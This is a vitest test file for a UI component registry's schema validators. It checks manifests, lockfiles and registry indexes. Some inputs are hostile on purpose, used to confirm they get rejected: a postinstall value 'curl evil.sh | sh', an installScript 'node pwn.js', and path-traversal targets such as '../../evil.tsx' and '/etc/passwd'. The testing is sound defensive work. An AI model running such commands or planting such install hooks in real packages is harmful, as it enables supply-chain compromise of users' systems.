import { describe, expect, it } from 'vitest';
import {
  isSafeRelativePath,
  validateLockfile,
  validateManifest,
  validateProjectConfig,
  validateRegistryIndex,
  validateVerificationRecord,
  validateWorkManifest,
  type MonokManifest,
  type WorkManifest,
} from './index.js';

const validManifest: MonokManifest = {
  schemaVersion: '1',
  id: '@monok/solid-button',
  name: 'Sculpted Solid Button',
  version: '0.1.0',
  kind: 'component',
  license: 'MIT',
  author: 'Monok UI Core Team',
  repository: 'https://github.com/monok-ui/monok-ui',
  behaviorContract: { id: '@monok/button', version: '1.0.0' },
  designPack: '@monok/sculpted-solid',
  ai: {
    summary: 'Sculpted solid action button with async pending and completion feedback.',
    useWhen: ['Primary form submission', 'Async save or payment actions'],
    avoidWhen: ['In-page navigation links without router integration'],
    composition: ['Pair with @monok/solid-sheet footer actions'],
  },
  implementations: [
    {
      id: 'react-web',
      target: { framework: 'react', platform: 'web' },
      distribution: 'source',
      maturity: 'preview',
      files: [
        {
          source: 'sources/solid-button/react-web/SolidButton.tsx',
          target: 'src/components/monok/SolidButton.tsx',
          sha256: 'a'.repeat(64),
        },
      ],
      dependencies: { '@monok-ui/core': '^0.1.0' },
      features: ['async-feedback', 'keyboard-activation'],
    },
  ],
};

describe('@monok-ui/registry-schema', () => {
  it('accepts a valid MonokManifest', () => {
    const res = validateManifest(validManifest);
    expect(res.ok).toBe(true);
  });

  it('rejects non-MIT licenses in strict marketplace mode', () => {
    const res = validateManifest({ ...validManifest, license: 'Apache-2.0' });
    expect(res.ok).toBe(false);
    if (!res.ok) {
      expect(res.errors.some((e) => e.path === 'license')).toBe(true);
    }
  });

  it('rejects missing or empty ai metadata', () => {
    const res = validateManifest({
      ...validManifest,
      ai: { summary: 'Test', useWhen: [], avoidWhen: ['Never'] },
    });
    expect(res.ok).toBe(false);
    if (!res.ok) {
      expect(res.errors.some((e) => e.path === 'ai.useWhen')).toBe(true);
    }
  });

  it('rejects path traversal and absolute paths in file entries', () => {
    expect(isSafeRelativePath('src/components/Button.tsx')).toBe(true);
    expect(isSafeRelativePath('../outside.tsx')).toBe(false);
    expect(isSafeRelativePath('/etc/passwd')).toBe(false);
    expect(isSafeRelativePath('C:\\Windows\\system32')).toBe(false);

    const res = validateManifest({
      ...validManifest,
      implementations: [
        {
          ...validManifest.implementations[0]!,
          files: [{ source: 'sources/a.tsx', target: '../../evil.tsx' }],
        },
      ],
    });
    expect(res.ok).toBe(false);
    if (!res.ok) {
      expect(res.errors.some((e) => e.path === 'implementations[0].files[0].target')).toBe(true);
    }
  });

  it('rejects forbidden installScript and postinstall supply-chain fields', () => {
    const topLevel = validateManifest({ ...validManifest, postinstall: 'curl evil.sh | sh' });
    expect(topLevel.ok).toBe(false);
    if (!topLevel.ok) {
      expect(topLevel.errors.some((e) => e.path === 'postinstall')).toBe(true);
    }

    const implLevel = validateManifest({
      ...validManifest,
      implementations: [{ ...validManifest.implementations[0]!, installScript: 'node pwn.js' }],
    });
    expect(implLevel.ok).toBe(false);
    if (!implLevel.ok) {
      expect(implLevel.errors.some((e) => e.path === 'implementations[0].installScript')).toBe(true);
    }
  });

  it('validates VerificationRecord, MonokProjectConfig, MonokLockfile, and RegistryIndex', () => {
    const vr = validateVerificationRecord({
      schemaVersion: '1',
      artifactId: '@monok/solid-button',
      version: '0.1.0',
      integrity: `sha256-${'b'.repeat(64)}`,
      target: { framework: 'react', platform: 'web' },
      environment: 'node-22-happy-dom',
      tier: 'official',
      verifiedAt: '2026-12-26T00:00:00.000Z',
      checks: {
        schema: { status: 'pass' },
        contrast: { status: 'pass', detail: 'min 4.82:1' },
      },
    });
    expect(vr.ok).toBe(true);

    const cfg = validateProjectConfig({
      schemaVersion: '1',
      framework: 'react',
      platform: 'web',
      paths: { components: 'src/components/monok' },
    });
    expect(cfg.ok).toBe(true);

    const lock = validateLockfile({
      schemaVersion: '1',
      entries: {
        '@monok/solid-button': {
          id: '@monok/solid-button',
          implementationId: 'react-web',
          version: '0.1.0',
          installedAt: '2026-12-26T00:00:00.000Z',
          target: { framework: 'react', platform: 'web' },
          contractVersion: '1.0.0',
          distribution: 'source',
          integrity: `sha256-${'c'.repeat(64)}`,
          files: {
            'src/components/monok/SolidButton.tsx': { sha256: 'a'.repeat(64) },
          },
        },
      },
    });
    expect(lock.ok).toBe(true);

    const idx = validateRegistryIndex({
      schemaVersion: '2',
      generatedAt: '2026-12-26T00:00:00.000Z',
      works: [
        {
          id: 'player-card',
          name: 'PlayerCard',
          prefix: 'player-card',
          kind: 'component',
          version: '0.1.0',
          license: 'MIT',
          category: 'media',
          origin: 'Inspired by Nocturne',
          platforms: { react: 'preview' },
          manifestPath: 'components/player-card/manifest.json',
          verification: { highestTier: 'official', records: [] },
          components: [
            {
              name: 'PlayerCard',
              ai: validManifest.ai,
              imports: {
                react: { package: '@monok-ui/player-card', export: 'PlayerCard', subpath: './react' },
              },
            },
          ],
        },
      ],
      nativeServices: [
        {
          id: '@monok/native-services',
          name: 'Monok Native Core Services',
          version: '0.2.0',
          kind: 'native-service',
          license: 'MIT',
          author: 'Monok UI Core Team',
          manifestPath: 'native/manifest.json',
          ai: validManifest.ai,
          implementations: [],
          verification: { highestTier: 'official', records: [] },
        },
      ],
    });
    expect(idx.ok).toBe(true);
  });

  it('validates schema v2 WorkManifest and rejects invalid shapes', () => {
    const validWork: WorkManifest = {
      schemaVersion: '2',
      id: 'player-card',
      name: 'PlayerCard',
      prefix: 'player-card',
      kind: 'component',
      version: '0.1.0',
      license: 'MIT',
      category: 'media',
      origin: 'Inspired by Nocturne',
      platforms: { react: 'preview', 'react-native': 'experimental' },
      dependencies: { 'lucide-react': '^1.98.0' },
      components: [
        {
          name: 'PlayerCard',
          ai: {
            summary: 'Audio player card.',
            useWhen: ['Playing a single track'],
            avoidWhen: ['Video playback'],
          },
          imports: {
            react: {
              package: '@monok-ui/player-card',
              export: 'PlayerCard',
              subpath: './react',
              styles: '@monok-ui/player-card/styles.css',
            },
            'react-native': {
              package: '@monok-ui/player-card',
              export: 'PlayerCard',
              subpath: './react-native',
            },
          },
        },
      ],
    };
    expect(validateWorkManifest(validWork).ok).toBe(true);
    expect(validateWorkManifest({ ...validWork, license: 'Apache-2.0' }).ok).toBe(false);
    expect(validateWorkManifest({ ...validWork, id: '@monok/player-card' }).ok).toBe(false);
    expect(validateWorkManifest({ ...validWork, components: [] }).ok).toBe(false);
  });
});
